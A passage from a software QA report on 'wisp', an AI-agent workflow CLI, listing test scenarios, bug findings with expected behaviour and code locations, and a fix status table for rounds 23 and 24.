   - `.wisp/wisp.yml`: `ev` (no `project:`), `triggers: { lab: { on: manual, workflow: ev } }`, applied. From the repo,
     `x trigger fire lab --payload @/tmp/wf23/ev.json` → `started`, the run ends `done`, but the agent ran in
     `/tmp/wf23/home/.wisp/scratch/01a23284c839…`; `workflows status <run> --json` → `project: null`. `x run ev` from the
     repo runs in the repo. Round 19 #4 noted "`workflow:` triggers in the same file run in the repo": that was the server's
     own folder (round 19's server started in the repo); since runs default to scratch, every scheduled, webhook or
     manual fire of a repo's workflow edits nothing in the repo, and says nothing.
   - Expected: a trigger declared in a repo's `.wisp/` runs its workflow in that repo (as `wisp run` does) unless the
     trigger or workflow names a project; else validate refuses it. Code: `run_workflow`
     (`plugins/automations/host/src/engine.rs:885`) sets `project` only from `spec.project` / the event's `cwd` (`:799`);
     the folder the trigger was declared in isn't kept. Related to the open R19 #4 (prompt/factory triggers).
2. **bug, low–medium**: validate doesn't check paths into lists, so typos read empty.
   - `s/fe.yml`: `plan` output `{ type: array, items: { properties: { path, why } } }`, `fix` foreach over
     `tasks.plan.output` with `${{ item.pth }}` → validate ✓, the agent got `pth=`. `s/fe2.yml` (foreach over
     `output.files`, items declare `path`) with `${{ item.owner }}` → validate ✓. `s/hy.yml`:
     `${{ tasks.list-files.output.files.length }}` (a JS habit) and `files.x` → validate ✓, read empty (`n=`). Round 15
     #2's expected named `item has no owner (path, risk)`; only the `meta.langg` half was done.
   - Expected: `item has no pth (its schema says path, why)`, and `files is a list: read files.0 (or files to get all)`.
     Code: `undeclared` (`plugins/workflows/core/src/lib.rs:249`): for an array with no `items.properties`, `inner` is
     `None` and the `?` at `:284` returns no problem; the `item` arm at `:145` accepts any path.
3. **bug, low**: a step whose name has a dot can be declared and needed but its output can never be read.
   - `s/dot.yml`: `lint.js: {…}`, `b: { needs: [lint.js], prompt: "… ${{ tasks.lint.js.output }}" }` → `` `tasks.lint.js.output`
     names no task ``, exit 1, though `lint.js` is right there. Without the read (`s/dot2.yml`) validate ✓ and it runs.
   - Expected: validate refuses a dot in a step name (`a step's name can't hold a dot: lint-js`), or the message says
     why it doesn't match. Code: the `tasks` arm at `plugins/workflows/core/src/lib.rs:117` splits the path on `.`.
4. **bug, low–medium**: a repeated `name=value` keeps only the last value, silently, even for a list input.
   - `x run rel version=1 targets=npm targets=brew --wait` → only `pub[1]`, the agent got `RELPUB brew`; `x run v
     --formula ../g3/vals.yml who=a who=b` → `who=b`. Nothing says `npm` or `a` was dropped. `targets=npm,brew` works.
   - Expected: values given twice for a list input are collected (`targets=npm targets=brew` = `[npm, brew]`), and a
     scalar given twice is refused (`who given twice: a, b`). Code: `inputs.insert` in `crates/wisp/src/tasks_cli.rs:397`
     and `:722`.
5. **bug, low**: `integer` refuses whole numbers written with `.0`.
   - `s/num.yml` (`failed: { type: integer }`), the agent answers `{"failed":3.0}` → `✗ count its output needs failed as
     a whole number (it gave {"failed":3.0})`, the run fails. CLI `i=3.0` → `input i is a integer, not "3.0"`; MCP
     `inputs: { i: 4.0 }` (what Python's `json.dumps(4.0)` sends) → `input i is a integer, not 4.0`. JSON Schema counts
     `3.0` as an integer. (`a integer`: the article is wrong too.)
   - Expected: a number with no fractional part passes `integer` (and is passed on as `3`); `7.5` still refused.
     Code: `"integer" => v.is_i64() || v.is_u64()` in `plugins/workflows/core/src/lib.rs:1064` and `:1092`, and the CLI's
     input check.
6. **missing feature, low–medium**: CI can't fail on drift between `.wisp/` and what's applied.
   - Edit a prompt in `.wisp/wisp.yml` without applying: `x diff` and `x plan` print `~ workflow/rel … 1 to change`,
     exit 0; `x diff --exit-code` → `wisp diff doesn't take --exit-code`, exit 2. Only parsing `diff --json` (`ops`
     non-empty) tells a CI job. ADR-0026 names drift as what `diff` is for.
   - Expected: `wisp diff --exit-code` (or `plan --detailed-exitcode`): 0 nothing to change, 2 changes, 1 error. Code: the
     `"apply" | "diff" | "validate" | "plan" | "destroy"` arm in `crates/wisp/src/main.rs:637`.
7. **UX gap, low**: the editor schema (`wisp schema`) doesn't describe a workflow's input declarations.
   - `wisp schema > wisp.schema.json`: `$defs.workflow.properties.inputs` is `{ type: object, additionalProperties: true }`;
     `budget` and `on` have no type. A YAML language server accepts `requried: true`, `type: int`, `budget: 5`, which
     `wisp validate` refuses; the steps (`workflow.StepSpec`) are fully described.
   - Expected: the input declaration shape (`type`, `enum`, `default`, `required`, `description`, `items`, `properties`)
     and `budget: { usd }` in the schema. Code: `WorkflowSpec.inputs: BTreeMap<String, Value>` and `budget`/`on:
     Option<Value>` in `plugins/workflows/api/src/lib.rs:102`.
8. **UX gap, low**: a trigger's payload is at `inputs.event.payload`, but the CLI hint says `inputs.event` and validate
   passes any field after it.
   - `trigger fire` says `--payload @file (the event its workflow reads as inputs.event)`; `ev` reads
     `${{ inputs.event.issue.number }}` → validate ✓, the agent got `issue= title=`. The run's `inputs.event` is `{at, key,
     on, payload: {issue: …}, subject, summary}`.
   - Expected: validate refuses `inputs.event.<x>` outside `at, key, on, payload, subject, summary` (`the payload is
     inputs.event.payload.issue.number`), and the hint says `inputs.event.payload`. Code:
     `plugins/workflows/core/src/lib.rs:140` (the `inputs.event` arm) and the `fire` refusal in
     `crates/wisp/src/trigger_cli.rs`.

## Round 24 (2026-12-01)

Run on a scratch wisp (`target/debug/wisp` at d8980ebc, copied to `/tmp/wf24/bin/wisp`, port 4956, `HOME=/tmp/wf24/home`,
`env -i`). Every `WISP_*_BIN` is `wisp-fake-agent`, `WISP_GH_BIN` is `wisp-fake-gh`; `FAKE_CREW_BLOCK_FILE=/tmp/wf24/block.json`
(rewritten before each run), `FAKE_GATE=/tmp/wf24/gate`, `FAKE_SAY=REVIEWME=>APPROVE`. Repos `/tmp/wf24/repo`, `repoA`, `repoB`
(each git-init'd with its own `.wisp/`), formulas in `/tmp/wf24/s/`. User MCP `/tmp/wf24/mcp.py`; lead agent MCP
`/tmp/wf24/hmcp.py` with a gated task's headers. `x` = the wrapper plus `[exit=N]`.

### Regression check

| Earlier finding | Now |
|---|---|
| R23 #1 a repo's trigger ran its workflow in scratch | holds: `trigger fire lab --payload @ev.json` → `project /private/tmp/wf24/repo`, the agent ran there and got `EVA issue=7`; a `schedule` trigger in `repoA/.wisp/` fired `mt` in `repoA` |
| R23 #3 a step named `lint.js` | holds: `tasks.lint.js: a step's name can't hold . or [ … try lint-js` |
| R23 #4 a repeated `k=v` | holds: `targets=npm targets=brew` → `targets given twice … (a list as targets=a,b)`, exit 2 |
| R23 #5 `integer` refused `3.0` | holds: `run cnt i=3.0 --wait` runs (the prompt shows `i=3.0`, not `3`) |
| R23 #8 `inputs.event` vs `inputs.event.payload` | holds: `${{ inputs.event.payload.issue.number }}` reads 7 |
| R22 #1, #6 (`@@`, several formula workflows) | hold: `who=@@oct` → `who=@oct`; `who=@nope` → the missing-file refusal; `run --formula r3.yml` → `declares r3, r4: name one` |
| R21 #2, #6; R20 #2, #5 (typo'd input words, `project: svc/api`, `@file` prompt) | hold: `requried isn't something wisp reads (did you mean required?)`, `svc/api is relative`, `write prompt: "${file(…)}"` |

Still open and seen again (not re-reported): R2 #6 (two repos declaring `review`: repoB's `apply` replaces repoA's, `run
review` in repoA ran `REVIEW_B`; now a replace, not a merge), R15 #7 (an unapplied `.wisp/` workflow → `no declared task …
named newwf`), R10 #8 / R12 #4 (`rerun last` after `run lng -d` reran the newest *step* `gate g2 LNGC` stand-alone;
`show`'s `(output: update wisp to see this)` after `run bld "…" --wait`), R20 #4 (a stopped run says `done 3`), R18 #4/#5
(trigger `nightly` → `pfr` with a required `pr` applies), R18 #8 (`on: { schedule: … }` → `should be string`).

### Scenarios

| # | Persona, goal and steps | Result |
|---|---|---|
| 1 | Dev lead: two-agent PR review. `prr` (`pr: integer` required), `review` with `matrix: { agent: [claude, codex] }`, `mode: plan`, object output; `sum` reads `${{ tasks.review.output.verdict }}`, fixed to `output[0].output.verdict`; `run prr pr=12 --wait` | PASS: validate explains a matrix output (`read tasks.review.output … or tasks.review.output[0].output.verdict`); claude got `--disallowedTools Edit …`, codex `sandbox_mode="read-only"`; `sum` got the JSON list and `first=approve` |
| 2 | Watching runs: `run lng -d` twice, `ls`, `ls --workflow lng`, `wait <run> --timeout 3` (exit 124), `workflows status`, release the gate, `stop <run>`, `wait`, `wait --json` | PASS: steps grouped under their run (`step of …`), titles and phases shown, `stopped`, exit 1 |
| 3 | Lead agent over `/api/mcp`: `workflows_run rel` (declared) with `targets: ["npm"]`; an inline `chk` whose step `a` gives a value outside its `enum`; `workflows_edit retry: [a]` after fixing the answer; end the turn | Runs and retry PASS (the retry's prompt says what the last try lacked; `b` got `CHKB yes`). **FAIL**: after the run ended `done`, the agent's next turns are `the workflow chk ended failed …` and then `… ended done` (finding 1) |
| 4 | User's harness over `wisp mcp`: inline `gw` with a gated step, `wisp_wait` on the run id (4 s) | PASS: `still running: call wisp_wait again`, each step's state |
| 5 | Prompt templates in files and multi-turn steps: `prompt: "${file(\"prompts/review.md\")}"` whose text holds `${{ inputs.pr }}`/`${{ inputs.area }}`; `mt.a` with `steps: [MT2, MT3]` and an output schema | PASS: `PFILE review PR 5 focusing on security`; the schema request rides only on the last turn (`MT3`), `b` got `MTB yes` |
| 6 | Team splitting `.wisp/` into files: `.wisp/workflows/sub.yml` (GitHub Actions habit) and `.wisp/sub2.yml`, each `wisp: 1` + one workflow; `validate`, `apply`, `run subwf` | **GAP**: both files skipped without a word (`✓ 2 resources`), `run subwf` → `no declared task … named subwf` (finding 3) |
| 7 | Nightly job: `triggers: { nightly: { on: schedule, cron: "0 3 * * *", workflow: pfr }, often: { …, cron: "every minute", workflow: mt } }` in `repoA/.wisp/`; `apply`, `trigger ls`, look at one trigger, `trigger log often` | Firing PASS (in `repoA`, `triggered by trigger:often`). **GAP**: `trigger show nightly` (also `info`, `status`, `describe`, `next`, `edit`) and `factory show bld` launched paid agent tasks (finding 4) |
| 8 | Rename a workflow a trigger runs: `mt` → `multi`, `validate`, `plan`, `apply --prune --yes`, restore | PASS: `apply --prune` and `plan --prune` refuse `triggers.often: no workflow named mt`, nothing applied (atomic). `validate` and plan without `--prune` say ✓ |
| 9 | Lead agent's run when the user stops the lead: `stop <lead>` while its `long2` step is gated; then find the agent's runs with `ls --workflow` | Stop PASS (run `stopped`, `a` failed, `b` skipped). **FAIL**: `ls --workflow rel` / `chk` / `long2` → `No tasks.` for runs an agent started; `show <run>` → `no task <run>` (finding 2) |
| 10 | Two repos, one name: repoA and repoB both declare `review`; `apply` in each, `plan` in repoA, `run review` in repoA | open R2 #6 (see above) |
| 11 | Factory from a repo's `.wisp/fac.wisp.yml`: `"add a div function" --factory bld --wait`, `run bld "add a mul function" --wait` | PASS: `▦ bld: ✓ build · ✓ review`, exit 0; `run <factory> "<task>"` works |
| 12 | Inputs on the CLI for a required integer: `run pfr`, `pr=abc`, `run pfr 5`, `--pr 5`, `--on nosuch pr=5` | PASS: `pfr needs pr=…`, `input pr is an integer, not "abc"`, the positional/flag forms refused with exit 2, `there's no machine nosuch` |

### Findings (round 24)

1. **bug, medium**: an agent that retries a failed step is later told the run failed, after it ended done.
   - Lead agent (gated turn) over `/api/mcp`: `workflows_run` with an inline `chk` (`a`'s output `verdict: { enum: [yes,
     no] }`, the agent answers `approve`) → the run ends failed. In the same turn the agent fixes it with `workflows_edit
     {id, retry: [a]}` → `a` and `b` done, run `done`. When the turn ends the agent gets two queued turns, in order:
     `wisp: the workflow chk ended failed (0 of 2 steps done …) - a [failed] … - b [skipped]`, then `wisp: the workflow chk
     ended done (2 of 2 …)`. Neither names the run id (round 8's finding 8), so the agent can't tell they're the same run
     and may retry or report a failure that no longer exists, spending a turn each.
   - Expected: when a run that already queued its "ended" message on the owner starts again (`retry`, `--add`), drop or
     replace that queued message, so the owner hears the run's last end only; and say the run id in the message. Code: the
     `runtime.followUp` queue at `plugins/workflows/host/src/run.rs:752`; `ended_message` (`:492`).
2. **bug, low–medium**: `wisp ls --workflow <name>` doesn't find runs an agent started.
   - A lead agent ran `rel` (declared) and inline `chk`/`long2` with `workflows_run`. Their steps are tasks (`rel · bump`,
     `workflowStep: {node: bump, run: 01a2328ed15a…}`, parent the lead), and `wait <run>` / `workflows status <run>` work.
     But `x ls --workflow rel` → `No tasks.` (also `chk`, `long2`), and `x show 01a2328ed15a…` → `no task …`, exit 4. Runs
     the user started (`gw`, `lng`) are listed with their steps. So "what did my agents run of `rel` today" has no answer
     from the CLI.
   - Expected: `ls --workflow rel` lists an agent's runs too (their steps, under the run id, or under the lead), and
     `show <run>` points at `workflows status <run>` when the id is a run without its own task. Code: `history`'s
     `runs` filter (`plugins/runtime/host/src/specs.rs:587`) matches only tasks whose `wisp.workflows` ext names the
     workflow (a run's own task); steps match via `parentId` in that list, and an agent's run has no task of its own.
3. **UX gap, medium**: a `.wisp/` file not named `wisp.yml` / `*.wisp.yml` is skipped without a word.
   - `repoA/.wisp/workflows/sub.yml` (the `.github/workflows/*.yml` habit) and `repoA/.wisp/sub2.yml`, each `wisp: 1` and
     one workflow: `x validate` → `✓ 2 resources in …/.wisp` (the other two files' resources only), `apply` adds nothing,
     `x run subwf --wait` → `no declared task, recipe or workflow named subwf`, exit 2. Nothing in the README or
     `plugins/workflows/README.md` says only `*.wisp.yml` is read.
   - Expected: `validate`/`plan`/`apply` say `workflows/sub.yml isn't read: name it sub.wisp.yml` for a `.yml`/`.yaml`
     under `.wisp/` (outside `modules/`, `tasks/`, …) that starts with `wisp:`; or read `.yml` files in `.wisp/` that
     start with `wisp:`. Code: `is_formula` and `files_in` (`crates/wisp/src/folder.rs:25`, `:61`).
4. **UX gap, low–medium**: `wisp trigger <verb> <a declared trigger>` / `wisp factory <verb> <a declared factory>` with
   a verb it doesn't have launches a paid agent task.
   - `x trigger show nightly`, `trigger info nightly`, `trigger status nightly`, `trigger describe nightly`, `trigger
     next nightly`, `trigger edit nightly`, `factory show bld`, `automations trigger show nightly` → each `◌ launched:
     trigger show nightly (…)`, a Full-auto agent in the repo. `trigger foo` and `factory ls` are refused, and
     `workflows show rel` → `wisp workflows has no show: …`. `trigger`/`factory` are in `PROMPT_GROUPS` (owner's audit
     I2 decision: `wisp trigger a build` is a prompt), so this is a refinement, not a reversal: the last word here is
     the name of an applied trigger/factory, which a prompt almost never ends with.
   - Expected: under a prompt group, an unknown verb followed by one word that names an applied resource of that group
     is a slip: `wisp trigger has no show: … (trigger ls --json shows nightly's spec)`. Code: `plugin_slip` /
     `PROMPT_GROUPS` (`crates/wisp/src/words.rs:927`, `:996`). Related to the open R22 #9 (`factories list`).

### Status (fix/wf-r25)

| Finding | Status |
|---|---|
| 1 told "ended failed" after a retry finished the run | fixed: the ended message names its run (`run <id>, …`); a run that starts again drops its queued "ended" and "a failed" messages from its owner's queue |
| 2 `ls --workflow` misses an agent's runs | fixed: an agent's run (on its task's `runs`) matches its steps; `show <run>` says it's a workflow run on task X and points at `workflows status` (exit 4) |
| 3 `.wisp/workflows/sub.yml` skipped without a word | fixed: a `.yml`/`.yaml` that starts with `wisp:` but isn't `*.wisp.yml` is said (`! workflows/sub.yml isn't read … name it sub.wisp.yml`) |
| 4 `trigger show nightly` launches an agent | fixed: under factory/trigger/later/crew/goal/plugin/budget/settings, another CLI's verb (`show`, `info`, `status`, `edit`, …) and one name is refused as a slip; `trigger show the logs` stays a prompt |
